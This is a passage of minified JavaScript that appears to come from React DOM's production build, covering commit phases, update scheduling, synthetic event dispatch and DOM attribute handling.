				(t.subtreeFlags & 10256) !== 0 || (t.flags & 10256) !== 0
					? ((l.callbackNode = null),
					  (l.callbackPriority = 0),
					  Z0(Su, function () {
							return oo(), null;
					  }))
					: ((l.callbackNode = null), (l.callbackPriority = 0)),
				(a = (t.flags & 13878) !== 0),
				(t.subtreeFlags & 13878) !== 0 || a)
			) {
				(a = b.T),
					(b.T = null),
					(u = A.p),
					(A.p = 2),
					(c = tl),
					(tl |= 4);
				try {
					U0(l, t, e);
				} finally {
					(tl = c), (A.p = u), (b.T = a);
				}
			}
			(Ol = 1), io(), fo(), so();
		}
	}
	function io() {
		if (Ol === 1) {
			Ol = 0;
			var l = ue,
				t = ra,
				e = (t.flags & 13878) !== 0;
			if ((t.subtreeFlags & 13878) !== 0 || e) {
				(e = b.T), (b.T = null);
				var a = A.p;
				A.p = 2;
				var u = tl;
				tl |= 4;
				try {
					Lr(t, l);
					var n = qi,
						c = Wf(l.containerInfo),
						i = n.focusedElem,
						f = n.selectionRange;
					if (
						c !== i &&
						i &&
						i.ownerDocument &&
						kf(i.ownerDocument.documentElement, i)
					) {
						if (f !== null && sc(i)) {
							var v = f.start,
								x = f.end;
							if (
								(x === void 0 && (x = v), "selectionStart" in i)
							)
								(i.selectionStart = v),
									(i.selectionEnd = Math.min(
										x,
										i.value.length
									));
							else {
								var p = i.ownerDocument || document,
									y = (p && p.defaultView) || window;
								if (y.getSelection) {
									var g = y.getSelection(),
										Y = i.textContent.length,
										H = Math.min(f.start, Y),
										nl =
											f.end === void 0
												? H
												: Math.min(f.end, Y);
									!g.extend &&
										H > nl &&
										((c = nl), (nl = H), (H = c));
									var d = Jf(i, H),
										o = Jf(i, nl);
									if (
										d &&
										o &&
										(g.rangeCount !== 1 ||
											g.anchorNode !== d.node ||
											g.anchorOffset !== d.offset ||
											g.focusNode !== o.node ||
											g.focusOffset !== o.offset)
									) {
										var m = p.createRange();
										m.setStart(d.node, d.offset),
											g.removeAllRanges(),
											H > nl
												? (g.addRange(m),
												  g.extend(o.node, o.offset))
												: (m.setEnd(o.node, o.offset),
												  g.addRange(m));
									}
								}
							}
						}
						for (p = [], g = i; (g = g.parentNode); )
							g.nodeType === 1 &&
								p.push({
									element: g,
									left: g.scrollLeft,
									top: g.scrollTop,
								});
						for (
							typeof i.focus == "function" && i.focus(), i = 0;
							i < p.length;
							i++
						) {
							var S = p[i];
							(S.element.scrollLeft = S.left),
								(S.element.scrollTop = S.top);
						}
					}
					(Mn = !!Ci), (qi = Ci = null);
				} finally {
					(tl = u), (A.p = a), (b.T = e);
				}
			}
			(l.current = t), (Ol = 2);
		}
	}
	function fo() {
		if (Ol === 2) {
			Ol = 0;
			var l = ue,
				t = ra,
				e = (t.flags & 8772) !== 0;
			if ((t.subtreeFlags & 8772) !== 0 || e) {
				(e = b.T), (b.T = null);
				var a = A.p;
				A.p = 2;
				var u = tl;
				tl |= 4;
				try {
					wr(l, t.alternate, t);
				} finally {
					(tl = u), (A.p = a), (b.T = e);
				}
			}
			Ol = 3;
		}
	}
	function so() {
		if (Ol === 4 || Ol === 3) {
			(Ol = 0), sd();
			var l = ue,
				t = ra,
				e = oa,
				a = $r;
			(t.subtreeFlags & 10256) !== 0 || (t.flags & 10256) !== 0
				? (Ol = 5)
				: ((Ol = 0), (ra = ue = null), ro(l, l.pendingLanes));
			var u = l.pendingLanes;
			if (
				(u === 0 && (ae = null),
				Qn(e),
				(t = t.stateNode),
				kl && typeof kl.onCommitFiberRoot == "function")
			)
				try {
					kl.onCommitFiberRoot(
						ba,
						t,
						void 0,
						(t.current.flags & 128) === 128
					);
				} catch {}
			if (a !== null) {
				(t = b.T), (u = A.p), (A.p = 2), (b.T = null);
				try {
					for (
						var n = l.onRecoverableError, c = 0;
						c < a.length;
						c++
					) {
						var i = a[c];
						n(i.value, { componentStack: i.stack });
					}
				} finally {
					(b.T = t), (A.p = u);
				}
			}
			(oa & 3) !== 0 && yn(),
				Et(l),
				(u = l.pendingLanes),
				(e & 4194090) !== 0 && (u & 42) !== 0
					? l === pi
						? au++
						: ((au = 0), (pi = l))
					: (au = 0),
				uu(0);
		}
	}
	function ro(l, t) {
		(l.pooledCacheLanes &= t) === 0 &&
			((t = l.pooledCache), t != null && ((l.pooledCache = null), Ba(t)));
	}
	function yn(l) {
		return io(), fo(), so(), oo();
	}
	function oo() {
		if (Ol !== 5) return !1;
		var l = ue,
			t = bi;
		bi = 0;
		var e = Qn(oa),
			a = b.T,
			u = A.p;
		try {
			(A.p = 32 > e ? 32 : e), (b.T = null), (e = Si), (Si = null);
			var n = ue,
				c = oa;
			if (((Ol = 0), (ra = ue = null), (oa = 0), (tl & 6) !== 0))
				throw Error(h(331));
			var i = tl;
			if (
				((tl |= 4),
				kr(n.current),
				Vr(n, n.current, c, e),
				(tl = i),
				uu(0, !1),
				kl && typeof kl.onPostCommitFiberRoot == "function")
			)
				try {
					kl.onPostCommitFiberRoot(ba, n);
				} catch {}
			return !0;
		} finally {
			(A.p = u), (b.T = a), ro(l, t);
		}
	}
	function ho(l, t, e) {
		(t = ct(e, t)),
			(t = Pc(l.stateNode, t, 2)),
			(l = kt(l, t, 2)),
			l !== null && (pa(l, 2), Et(l));
	}
	function il(l, t, e) {
		if (l.tag === 3) ho(l, l, e);
		else
			for (; t !== null; ) {
				if (t.tag === 3) {
					ho(t, l, e);
					break;
				} else if (t.tag === 1) {
					var a = t.stateNode;
					if (
						typeof t.type.getDerivedStateFromError == "function" ||
						(typeof a.componentDidCatch == "function" &&
							(ae === null || !ae.has(a)))
					) {
						(l = ct(e, l)),
							(e = yr(2)),
							(a = kt(t, e, 2)),
							a !== null && (gr(e, a, t, l), pa(a, 2), Et(a));
						break;
					}
				}
				t = t.return;
			}
	}
	function ji(l, t, e) {
		var a = l.pingCache;
		if (a === null) {
			a = l.pingCache = new q0();
			var u = new Set();
			a.set(t, u);
		} else (u = a.get(t)), u === void 0 && ((u = new Set()), a.set(t, u));
		u.has(e) ||
			((vi = !0), u.add(e), (l = X0.bind(null, l, t, e)), t.then(l, l));
	}
	function X0(l, t, e) {
		var a = l.pingCache;
		a !== null && a.delete(t),
			(l.pingedLanes |= l.suspendedLanes & e),
			(l.warmLanes &= ~e),
			fl === l &&
				(J & e) === e &&
				(hl === 4 ||
				(hl === 3 && (J & 62914560) === J && 300 > xt() - xi)
					? (tl & 2) === 0 && da(l, 0)
					: (yi |= e),
				sa === J && (sa = 0)),
			Et(l);
	}
	function mo(l, t) {
		t === 0 && (t = sf()), (l = ke(l, t)), l !== null && (pa(l, t), Et(l));
	}
	function Q0(l) {
		var t = l.memoizedState,
			e = 0;
		t !== null && (e = t.retryLane), mo(l, e);
	}
	function L0(l, t) {
		var e = 0;
		switch (l.tag) {
			case 13:
				var a = l.stateNode,
					u = l.memoizedState;
				u !== null && (e = u.retryLane);
				break;
			case 19:
				a = l.stateNode;
				break;
			case 22:
				a = l.stateNode._retryCache;
				break;
			default:
				throw Error(h(314));
		}
		a !== null && a.delete(t), mo(l, e);
	}
	function Z0(l, t) {
		return Yn(l, t);
	}
	var gn = null,
		ma = null,
		zi = !1,
		xn = !1,
		Ai = !1,
		Re = 0;
	function Et(l) {
		l !== ma &&
			l.next === null &&
			(ma === null ? (gn = ma = l) : (ma = ma.next = l)),
			(xn = !0),
			zi || ((zi = !0), K0());
	}
	function uu(l, t) {
		if (!Ai && xn) {
			Ai = !0;
			do
				for (var e = !1, a = gn; a !== null; ) {
					if (l !== 0) {
						var u = a.pendingLanes;
						if (u === 0) var n = 0;
						else {
							var c = a.suspendedLanes,
								i = a.pingedLanes;
							(n = (1 << (31 - Wl(42 | l) + 1)) - 1),
								(n &= u & ~(c & ~i)),
								(n =
									n & 201326741
										? (n & 201326741) | 1
										: n
										? n | 2
										: 0);
						}
						n !== 0 && ((e = !0), xo(a, n));
					} else
						(n = J),
							(n = Eu(
								a,
								a === fl ? n : 0,
								a.cancelPendingCommit !== null ||
									a.timeoutHandle !== -1
							)),
							(n & 3) === 0 || Sa(a, n) || ((e = !0), xo(a, n));
					a = a.next;
				}
			while (e);
			Ai = !1;
		}
	}
	function V0() {
		vo();
	}
	function vo() {
		xn = zi = !1;
		var l = 0;
		Re !== 0 && (lh() && (l = Re), (Re = 0));
		for (var t = xt(), e = null, a = gn; a !== null; ) {
			var u = a.next,
				n = yo(a, t);
			n === 0
				? ((a.next = null),
				  e === null ? (gn = u) : (e.next = u),
				  u === null && (ma = e))
				: ((e = a), (l !== 0 || (n & 3) !== 0) && (xn = !0)),
				(a = u);
		}
		uu(l);
	}
	function yo(l, t) {
		for (
			var e = l.suspendedLanes,
				a = l.pingedLanes,
				u = l.expirationTimes,
				n = l.pendingLanes & -62914561;
			0 < n;

		) {
			var c = 31 - Wl(n),
				i = 1 << c,
				f = u[c];
			f === -1
				? ((i & e) === 0 || (i & a) !== 0) && (u[c] = gd(i, t))
				: f <= t && (l.expiredLanes |= i),
				(n &= ~i);
		}
		if (
			((t = fl),
			(e = J),
			(e = Eu(
				l,
				l === t ? e : 0,
				l.cancelPendingCommit !== null || l.timeoutHandle !== -1
			)),
			(a = l.callbackNode),
			e === 0 ||
				(l === t && (el === 2 || el === 9)) ||
				l.cancelPendingCommit !== null)
		)
			return (
				a !== null && a !== null && wn(a),
				(l.callbackNode = null),
				(l.callbackPriority = 0)
			);
		if ((e & 3) === 0 || Sa(l, e)) {
			if (((t = e & -e), t === l.callbackPriority)) return t;
			switch ((a !== null && wn(a), Qn(e))) {
				case 2:
				case 8:
					e = nf;
					break;
				case 32:
					e = Su;
					break;
				case 268435456:
					e = cf;
					break;
				default:
					e = Su;
			}
			return (
				(a = go.bind(null, l)),
				(e = Yn(e, a)),
				(l.callbackPriority = t),
				(l.callbackNode = e),
				t
			);
		}
		return (
			a !== null && a !== null && wn(a),
			(l.callbackPriority = 2),
			(l.callbackNode = null),
			2
		);
	}
	function go(l, t) {
		if (Ol !== 0 && Ol !== 5)
			return (l.callbackNode = null), (l.callbackPriority = 0), null;
		var e = l.callbackNode;
		if (yn() && l.callbackNode !== e) return null;
		var a = J;
		return (
			(a = Eu(
				l,
				l === fl ? a : 0,
				l.cancelPendingCommit !== null || l.timeoutHandle !== -1
			)),
			a === 0
				? null
				: (Ir(l, a, t),
				  yo(l, xt()),
				  l.callbackNode != null && l.callbackNode === e
						? go.bind(null, l)
						: null)
		);
	}
	function xo(l, t) {
		if (yn()) return null;
		Ir(l, t, !0);
	}
	function K0() {
		eh(function () {
			(tl & 6) !== 0 ? Yn(uf, V0) : vo();
		});
	}
	function Mi() {
		return Re === 0 && (Re = ff()), Re;
	}
	function bo(l) {
		return l == null || typeof l == "symbol" || typeof l == "boolean"
			? null
			: typeof l == "function"
			? l
			: Mu("" + l);
	}
	function So(l, t) {
		var e = t.ownerDocument.createElement("input");
		return (
			(e.name = t.name),
			(e.value = t.value),
			l.id && e.setAttribute("form", l.id),
			t.parentNode.insertBefore(e, t),
			(l = new FormData(l)),
			e.parentNode.removeChild(e),
			l
		);
	}
	function J0(l, t, e, a, u) {
		if (t === "submit" && e && e.stateNode === u) {
			var n = bo((u[Yl] || null).action),
				c = a.submitter;
			c &&
				((t = (t = c[Yl] || null)
					? bo(t.formAction)
					: c.getAttribute("formAction")),
				t !== null && ((n = t), (c = null)));
			var i = new Ru("action", "action", null, a, u);
			l.push({
				event: i,
				listeners: [
					{
						instance: null,
						listener: function () {
							if (a.defaultPrevented) {
								if (Re !== 0) {
									var f = c ? So(u, c) : new FormData(u);
									kc(
										e,
										{
											pending: !0,
											data: f,
											method: u.method,
											action: n,
										},
										null,
										f
									);
								}
							} else
								typeof n == "function" &&
									(i.preventDefault(),
									(f = c ? So(u, c) : new FormData(u)),
									kc(
										e,
										{
											pending: !0,
											data: f,
											method: u.method,
											action: n,
										},
										n,
										f
									));
						},
						currentTarget: u,
					},
				],
			});
		}
	}
	for (var Oi = 0; Oi < hc.length; Oi++) {
		var _i = hc[Oi],
			k0 = _i.toLowerCase(),
			W0 = _i[0].toUpperCase() + _i.slice(1);
		mt(k0, "on" + W0);
	}
	mt(If, "onAnimationEnd"),
		mt(Pf, "onAnimationIteration"),
		mt(ls, "onAnimationStart"),
		mt("dblclick", "onDoubleClick"),
		mt("focusin", "onFocus"),
		mt("focusout", "onBlur"),
		mt(d0, "onTransitionRun"),
		mt(h0, "onTransitionStart"),
		mt(m0, "onTransitionCancel"),
		mt(ts, "onTransitionEnd"),
		Ye("onMouseEnter", ["mouseout", "mouseover"]),
		Ye("onMouseLeave", ["mouseout", "mouseover"]),
		Ye("onPointerEnter", ["pointerout", "pointerover"]),
		Ye("onPointerLeave", ["pointerout", "pointerover"]),
		ye(
			"onChange",
			"change click focusin focusout input keydown keyup selectionchange".split(
				" "
			)
		),
		ye(
			"onSelect",
			"focusout contextmenu dragend focusin keydown keyup mousedown mouseup selectionchange".split(
				" "
			)
		),
		ye("onBeforeInput", [
			"compositionend",
			"keypress",
			"textInput",
			"paste",
		]),
		ye(
			"onCompositionEnd",
			"compositionend focusout keydown keypress keyup mousedown".split(
				" "
			)
		),
		ye(
			"onCompositionStart",
			"compositionstart focusout keydown keypress keyup mousedown".split(
				" "
			)
		),
		ye(
			"onCompositionUpdate",
			"compositionupdate focusout keydown keypress keyup mousedown".split(
				" "
			)
		);
	var nu =
			"abort canplay canplaythrough durationchange emptied encrypted ended error loadeddata loadedmetadata loadstart pause play playing progress ratechange resize seeked seeking stalled suspend timeupdate volumechange waiting".split(
				" "
			),
		$0 = new Set(
			"beforetoggle cancel close invalid load scroll scrollend toggle"
				.split(" ")
				.concat(nu)
		);
	function po(l, t) {
		t = (t & 4) !== 0;
		for (var e = 0; e < l.length; e++) {
			var a = l[e],
				u = a.event;
			a = a.listeners;
			l: {
				var n = void 0;
				if (t)
					for (var c = a.length - 1; 0 <= c; c--) {
						var i = a[c],
							f = i.instance,
							v = i.currentTarget;
						if (
							((i = i.listener),
							f !== n && u.isPropagationStopped())
						)
							break l;
						(n = i), (u.currentTarget = v);
						try {
							n(u);
						} catch (x) {
							un(x);
						}
						(u.currentTarget = null), (n = f);
					}
				else
					for (c = 0; c < a.length; c++) {
						if (
							((i = a[c]),
							(f = i.instance),
							(v = i.currentTarget),
							(i = i.listener),
							f !== n && u.isPropagationStopped())
						)
							break l;
						(n = i), (u.currentTarget = v);
						try {
							n(u);
						} catch (x) {
							un(x);
						}
						(u.currentTarget = null), (n = f);
					}
			}
		}
	}
	function K(l, t) {
		var e = t[Ln];
		e === void 0 && (e = t[Ln] = new Set());
		var a = l + "__bubble";
		e.has(a) || (To(t, l, 2, !1), e.add(a));
	}
	function Di(l, t, e) {
		var a = 0;
		t && (a |= 4), To(e, l, a, t);
	}
	var bn = "_reactListening" + Math.random().toString(36).slice(2);
	function Ri(l) {
		if (!l[bn]) {
			(l[bn] = !0),
				mf.forEach(function (e) {
					e !== "selectionchange" &&
						($0.has(e) || Di(e, !1, l), Di(e, !0, l));
				});
			var t = l.nodeType === 9 ? l : l.ownerDocument;
			t === null || t[bn] || ((t[bn] = !0), Di("selectionchange", !1, t));
		}
	}
	function To(l, t, e, a) {
		switch (Ko(t)) {
			case 2:
				var u = Eh;
				break;
			case 8:
				u = Nh;
				break;
			default:
				u = Ki;
		}
		(e = u.bind(null, t, e, l)),
			(u = void 0),
			!lc ||
				(t !== "touchstart" && t !== "touchmove" && t !== "wheel") ||
				(u = !0),
			a
				? u !== void 0
					? l.addEventListener(t, e, { capture: !0, passive: u })
					: l.addEventListener(t, e, !0)
				: u !== void 0
				? l.addEventListener(t, e, { passive: u })
				: l.addEventListener(t, e, !1);
	}
	function Ui(l, t, e, a, u) {
		var n = a;
		if ((t & 1) === 0 && (t & 2) === 0 && a !== null)
			l: for (;;) {
				if (a === null) return;
				var c = a.tag;
				if (c === 3 || c === 4) {
					var i = a.stateNode.containerInfo;
					if (i === u) break;
					if (c === 4)
						for (c = a.return; c !== null; ) {
							var f = c.tag;
							if (
								(f === 3 || f === 4) &&
								c.stateNode.containerInfo === u
							)
								return;
							c = c.return;
						}
					for (; i !== null; ) {
						if (((c = Ce(i)), c === null)) return;
						if (
							((f = c.tag),
							f === 5 || f === 6 || f === 26 || f === 27)
						) {
							a = n = c;
							continue l;
						}
						i = i.parentNode;
					}
				}
				a = a.return;
			}
		Mf(function () {
			var v = n,
				x = In(e),
				p = [];
			l: {
				var y = es.get(l);
				if (y !== void 0) {
					var g = Ru,
						Y = l;
					switch (l) {
						case "keypress":
							if (_u(e) === 0) break l;
						case "keydown":
						case "keyup":
							g = Zd;
							break;
						case "focusin":
							(Y = "focus"), (g = uc);
							break;
						case "focusout":
							(Y = "blur"), (g = uc);
							break;
						case "beforeblur":
						case "afterblur":
							g = uc;
							break;
						case "click":
							if (e.button === 2) break l;
						case "auxclick":
						case "dblclick":
						case "mousedown":
						case "mousemove":
						case "mouseup":
						case "mouseout":
						case "mouseover":
						case "contextmenu":
							g = Df;
							break;
						case "drag":
						case "dragend":
						case "dragenter":
						case "dragexit":
						case "dragleave":
						case "dragover":
						case "dragstart":
						case "drop":
							g = Rd;
							break;
						case "touchcancel":
						case "touchend":
						case "touchmove":
						case "touchstart":
							g = Jd;
							break;
						case If:
						case Pf:
						case ls:
							g = Cd;
							break;
						case ts:
							g = Wd;
							break;
						case "scroll":
						case "scrollend":
							g = _d;
							break;
						case "wheel":
							g = Fd;
							break;
						case "copy":
						case "cut":
						case "paste":
							g = Bd;
							break;
						case "gotpointercapture":
						case "lostpointercapture":
						case "pointercancel":
						case "pointerdown":
						case "pointermove":
						case "pointerout":
						case "pointerover":
						case "pointerup":
							g = Uf;
							break;
						case "toggle":
						case "beforetoggle":
							g = Pd;
					}
					var H = (t & 4) !== 0,
						nl = !H && (l === "scroll" || l === "scrollend"),
						d = H ? (y !== null ? y + "Capture" : null) : y;
					H = [];
					for (var o = v, m; o !== null; ) {
						var S = o;
						if (
							((m = S.stateNode),
							(S = S.tag),
							(S !== 5 && S !== 26 && S !== 27) ||
								m === null ||
								d === null ||
								((S = Na(o, d)),
								S != null && H.push(cu(o, S, m))),
							nl)
						)
							break;
						o = o.return;
					}
					0 < H.length &&
						((y = new g(y, Y, null, e, x)),
						p.push({ event: y, listeners: H }));
				}
			}
			if ((t & 7) === 0) {
				l: {
					if (
						((y = l === "mouseover" || l === "pointerover"),
						(g = l === "mouseout" || l === "pointerout"),
						y &&
							e !== Fn &&
							(Y = e.relatedTarget || e.fromElement) &&
							(Ce(Y) || Y[He]))
					)
						break l;
					if (
						(g || y) &&
						((y =
							x.window === x
								? x
								: (y = x.ownerDocument)
								? y.defaultView || y.parentWindow
								: window),
						g
							? ((Y = e.relatedTarget || e.toElement),
							  (g = v),
							  (Y = Y ? Ce(Y) : null),
							  Y !== null &&
									((nl = X(Y)),
									(H = Y.tag),
									Y !== nl ||
										(H !== 5 && H !== 27 && H !== 6)) &&
									(Y = null))
							: ((g = null), (Y = v)),
						g !== Y)
					) {
						if (
							((H = Df),
							(S = "onMouseLeave"),
							(d = "onMouseEnter"),
							(o = "mouse"),
							(l === "pointerout" || l === "pointerover") &&
								((H = Uf),
								(S = "onPointerLeave"),
								(d = "onPointerEnter"),
								(o = "pointer")),
							(nl = g == null ? y : Ea(g)),
							(m = Y == null ? y : Ea(Y)),
							(y = new H(S, o + "leave", g, e, x)),
							(y.target = nl),
							(y.relatedTarget = m),
							(S = null),
							Ce(x) === v &&
								((H = new H(d, o + "enter", Y, e, x)),
								(H.target = m),
								(H.relatedTarget = nl),
								(S = H)),
							(nl = S),
							g && Y)
						)
							t: {
								for (H = g, d = Y, o = 0, m = H; m; m = va(m))
									o++;
								for (m = 0, S = d; S; S = va(S)) m++;
								for (; 0 < o - m; ) (H = va(H)), o--;
								for (; 0 < m - o; ) (d = va(d)), m--;
								for (; o--; ) {
									if (
										H === d ||
										(d !== null && H === d.alternate)
									)
										break t;
									(H = va(H)), (d = va(d));
								}
								H = null;
							}
						else H = null;
						g !== null && Eo(p, y, g, H, !1),
							Y !== null && nl !== null && Eo(p, nl, Y, H, !0);
					}
				}
				l: {
					if (
						((y = v ? Ea(v) : window),
						(g = y.nodeName && y.nodeName.toLowerCase()),
						g === "select" || (g === "input" && y.type === "file"))
					)
						var O = Xf;
					else if (wf(y))
						if (Qf) O = s0;
						else {
							O = i0;
							var Z = c0;
						}
					else
						(g = y.nodeName),
							!g ||
							g.toLowerCase() !== "input" ||
							(y.type !== "checkbox" && y.type !== "radio")
								? v && $n(v.elementType) && (O = Xf)
								: (O = f0);
					if (O && (O = O(l, v))) {
						Gf(p, O, e, x);
						break l;
					}
					Z && Z(l, y, v),
						l === "focusout" &&
							v &&
							y.type === "number" &&
							v.memoizedProps.value != null &&
							Wn(y, "number", y.value);
				}
				switch (((Z = v ? Ea(v) : window), l)) {
					case "focusin":
						(wf(Z) || Z.contentEditable === "true") &&
							((Ve = Z), (rc = v), (Ra = null));
						break;
					case "focusout":
						Ra = rc = Ve = null;
						break;
					case "mousedown":
						oc = !0;
						break;
					case "contextmenu":
					case "mouseup":
					case "dragend":
						(oc = !1), $f(p, e, x);
						break;
					case "selectionchange":
						if (o0) break;
					case "keydown":
					case "keyup":
						$f(p, e, x);
				}
				var D;
				if (cc)
					l: {
						switch (l) {
							case "compositionstart":
								var q = "onCompositionStart";
								break l;
							case "compositionend":
								q = "onCompositionEnd";
								break l;
							case "compositionupdate":
								q = "onCompositionUpdate";
								break l;
						}
						q = void 0;
					}
				else
					Ze
						? Bf(l, e) && (q = "onCompositionEnd")
						: l === "keydown" &&
						  e.keyCode === 229 &&
						  (q = "onCompositionStart");
				q &&
					(Hf &&
						e.locale !== "ko" &&
						(Ze || q !== "onCompositionStart"
							? q === "onCompositionEnd" && Ze && (D = Of())
							: ((Zt = x),
							  (tc = "value" in Zt ? Zt.value : Zt.textContent),
							  (Ze = !0))),
					(Z = Sn(v, q)),
					0 < Z.length &&
						((q = new Rf(q, l, null, e, x)),
						p.push({ event: q, listeners: Z }),
						D
							? (q.data = D)
							: ((D = Yf(e)), D !== null && (q.data = D)))),
					(D = t0 ? e0(l, e) : a0(l, e)) &&
						((q = Sn(v, "onBeforeInput")),
						0 < q.length &&
							((Z = new Rf(
								"onBeforeInput",
								"beforeinput",
								null,
								e,
								x
							)),
							p.push({ event: Z, listeners: q }),
							(Z.data = D))),
					J0(p, l, v, e, x);
			}
			po(p, t);
		});
	}
	function cu(l, t, e) {
		return { instance: l, listener: t, currentTarget: e };
	}
	function Sn(l, t) {
		for (var e = t + "Capture", a = []; l !== null; ) {
			var u = l,
				n = u.stateNode;
			if (
				((u = u.tag),
				(u !== 5 && u !== 26 && u !== 27) ||
					n === null ||
					((u = Na(l, e)),
					u != null && a.unshift(cu(l, u, n)),
					(u = Na(l, t)),
					u != null && a.push(cu(l, u, n))),
				l.tag === 3)
			)
				return a;
			l = l.return;
		}
		return [];
	}
	function va(l) {
		if (l === null) return null;
		do l = l.return;
		while (l && l.tag !== 5 && l.tag !== 27);
		return l || null;
	}
	function Eo(l, t, e, a, u) {
		for (var n = t._reactName, c = []; e !== null && e !== a; ) {
			var i = e,
				f = i.alternate,
				v = i.stateNode;
			if (((i = i.tag), f !== null && f === a)) break;
			(i !== 5 && i !== 26 && i !== 27) ||
				v === null ||
				((f = v),
				u
					? ((v = Na(e, n)), v != null && c.unshift(cu(e, v, f)))
					: u || ((v = Na(e, n)), v != null && c.push(cu(e, v, f)))),
				(e = e.return);
		}
		c.length !== 0 && l.push({ event: t, listeners: c });
	}
	var F0 = /\r\n?/g,
		I0 = /\u0000|\uFFFD/g;
	function No(l) {
		return (typeof l == "string" ? l : "" + l)
			.replace(
				F0,
				`
`
			)
			.replace(I0, "");
	}
	function jo(l, t) {
		return (t = No(t)), No(l) === t;
	}
	function pn() {}
	function ul(l, t, e, a, u, n) {
		switch (e) {
			case "children":
				typeof a == "string"
					? t === "body" || (t === "textarea" && a === "") || Xe(l, a)
					: (typeof a == "number" || typeof a == "bigint") &&
					  t !== "body" &&
					  Xe(l, "" + a);
				break;
			case "className":
				ju(l, "class", a);
				break;
			case "tabIndex":
				ju(l, "tabindex", a);
				break;
			case "dir":
			case "role":
			case "viewBox":
			case "width":
			case "height":
				ju(l, e, a);
				break;
			case "style":
				zf(l, a, n);
				break;
			case "data":
				if (t !== "object") {
					ju(l, "data", a);
					break;
				}
			case "src":
			case "href":
				if (a === "" && (t !== "a" || e !== "href")) {
					l.removeAttribute(e);
					break;
				}
				if (
					a == null ||
					typeof a == "function" ||
					typeof a == "symbol" ||
					typeof a == "boolean"
				) {
					l.removeAttribute(e);
					break;
				}
				(a = Mu("" + a)), l.setAttribute(e, a);
				break;
			case "action":
			case "formAction":
				if (typeof a == "function") {
					l.setAttribute(
						e,
						"javascript:throw new Error('A React form was unexpectedly submitted. If you called form.submit() manually, consider using form.requestSubmit() instead. If you\\'re trying to use event.stopPropagation() in a submit event handler, consider also calling event.preventDefault().')"
					);
					break;
				} else
					typeof n == "function" &&
						(e === "formAction"
							? (t !== "input" &&
									ul(l, t, "name", u.name, u, null),
							  ul(l, t, "formEncType", u.formEncType, u, null),
							  ul(l, t, "formMethod", u.formMethod, u, null),
							  ul(l, t, "formTarget", u.formTarget, u, null))
							: (ul(l, t, "encType", u.encType, u, null),
							  ul(l, t, "method", u.method, u, null),
							  ul(l, t, "target", u.target, u, null)));
				if (
					a == null ||
					typeof a == "symbol" ||
					typeof a == "boolean"
				) {
					l.removeAttribute(e);
					break;
				}
				(a = Mu("" + a)), l.setAttribute(e, a);
				break;
			case "onClick":
				a != null && (l.onclick = pn);
				break;
			case "onScroll":
				a != null && K("scroll", l);
				break;
			case "onScrollEnd":
				a != null && K("scrollend", l);
				break;
			case "dangerouslySetInnerHTML":
				if (a != null) {
					if (typeof a != "object" || !("__html" in a))
						throw Error(h(61));
					if (((e = a.__html), e != null)) {
						if (u.children != null) throw Error(h(60));
						l.innerHTML = e;
					}
				}
				break;
			case "multiple":
				l.multiple =
					a && typeof a != "function" && typeof a != "symbol";
				break;
			case "muted":
				l.muted = a && typeof a != "function" && typeof a != "symbol";
				break;
			case "suppressContentEditableWarning":
			case "suppressHydrationWarning":
			case "defaultValue":
			case "defaultChecked":
			case "innerHTML":
			case "ref":
				break;
			case "autoFocus":
				break;
			case "xlinkHref":
				if (
					a == null ||
					typeof a == "function" ||
					typeof a == "boolean" ||
					typeof a == "symbol"
				) {
					l.removeAttribute("xlink:href");
					break;
				}
				(e = Mu("" + a)),
					l.setAttributeNS(
						"http://www.w3.org/1999/xlink",
						"xlink:href",
						e
					);
				break;
			case "contentEditable":
			case "spellCheck":
			case "draggable":
			case "value":
			case "autoReverse":
			case "externalResourcesRequired":
			case "focusable":
			case "preserveAlpha":
				a != null && typeof a != "function" && typeof a != "symbol"
					? l.setAttribute(e, "" + a)
					: l.removeAttribute(e);
				break;
			case "inert":
			case "allowFullScreen":
			case "async":
			case "autoPlay":
			case "controls":
			case "default":
			case "defer":
			case "disabled":
			case "disablePictureInPicture":
			case "disableRemotePlayback":
			case "formNoValidate":
			case "hidden":
			case "loop":
			case "noModule":
			case "noValidate":
			case "open":
			case "playsInline":
			case "readOnly":
			case "required":
			case "reversed":
			case "scoped":
			case "seamless":
			case "itemScope":
				a && typeof a != "function" && typeof a != "symbol"
					? l.setAttribute(e, "")
					: l.removeAttribute(e);
				break;
			case "capture":
			case "download":
				a === !0
					? l.setAttribute(e, "")
					: a !== !1 &&
					  a != null &&
					  typeof a != "function" &&
					  typeof a != "symbol"
					? l.setAttribute(e, a)
					: l.removeAttribute(e);
				break;
			case "cols":
			case "rows":
			case "size":
			case "span":
				a != null &&
				typeof a != "function" &&
				typeof a != "symbol" &&
				!isNaN(a) &&
				1 <= a
					? l.setAttribute(e, a)
					: l.removeAttribute(e);
				break;
			case "rowSpan":
			case "start":
				a == null ||
				typeof a == "function" ||
				typeof a == "symbol" ||
				isNaN(a)
					? l.removeAttribute(e)
					: l.setAttribute(e, a);
				break;
			case "popover":
				K("beforetoggle", l), K("toggle", l), Nu(l, "popover", a);
				break;
			case "xlinkActuate":
				zt(l, "http://www.w3.org/1999/xlink", "xlink:actuate", a);
				break;
			case "xlinkArcrole":
				zt(l, "http://www.w3.org/1999/xlink", "xlink:arcrole", a);
				break;
			case "xlinkRole":
				zt(l, "http://www.w3.org/1999/xlink", "xlink:role", a);
				break;
			case "xlinkShow":
				zt(l, "http://www.w3.org/1999/xlink", "xlink:show", a);
				break;
			case "xlinkTitle":
				zt(l, "http://www.w3.org/1999/xlink", "xlink:title", a);
				break;
			case "xlinkType":
				zt(l, "http://www.w3.org/1999/xlink", "xlink:type", a);
				break;
			case "xmlBase":
				zt(l, "http://www.w3.org/XML/1998/namespace", "xml:base", a);
				break;
			case "xmlLang":
				zt(l, "http://www.w3.org/XML/1998/namespace", "xml:lang", a);
				break;
			case "xmlSpace":
				zt(l, "http://www.w3.org/XML/1998/namespace", "xml:space", a);
				break;
			case "is":
				Nu(l, "is", a);
				break;
			case "innerText":
			case "textContent":
				break;
			default:
				(!(2 < e.length) ||
					(e[0] !== "o" && e[0] !== "O") ||
					(e[1] !== "n" && e[1] !== "N")) &&
					((e = Md.get(e) || e), Nu(l, e, a));
		}
	}
	function Hi(l, t, e, a, u, n) {
		switch (e) {
			case "style":
				zf(l, a, n);
				break;
			case "dangerouslySetInnerHTML":
				if (a != null) {
					if (typeof a != "object" || !("__html" in a))
						throw Error(h(61));
					if (((e = a.__html), e != null)) {
						if (u.children != null) throw Error(h(60));
						l.innerHTML = e;
					}
				}
				break;
			case "children":
				typeof a == "string"
					? Xe(l, a)
					: (typeof a == "number" || typeof a == "bigint") &&
					  Xe(l, "" + a);
				break;
			case "onScroll":
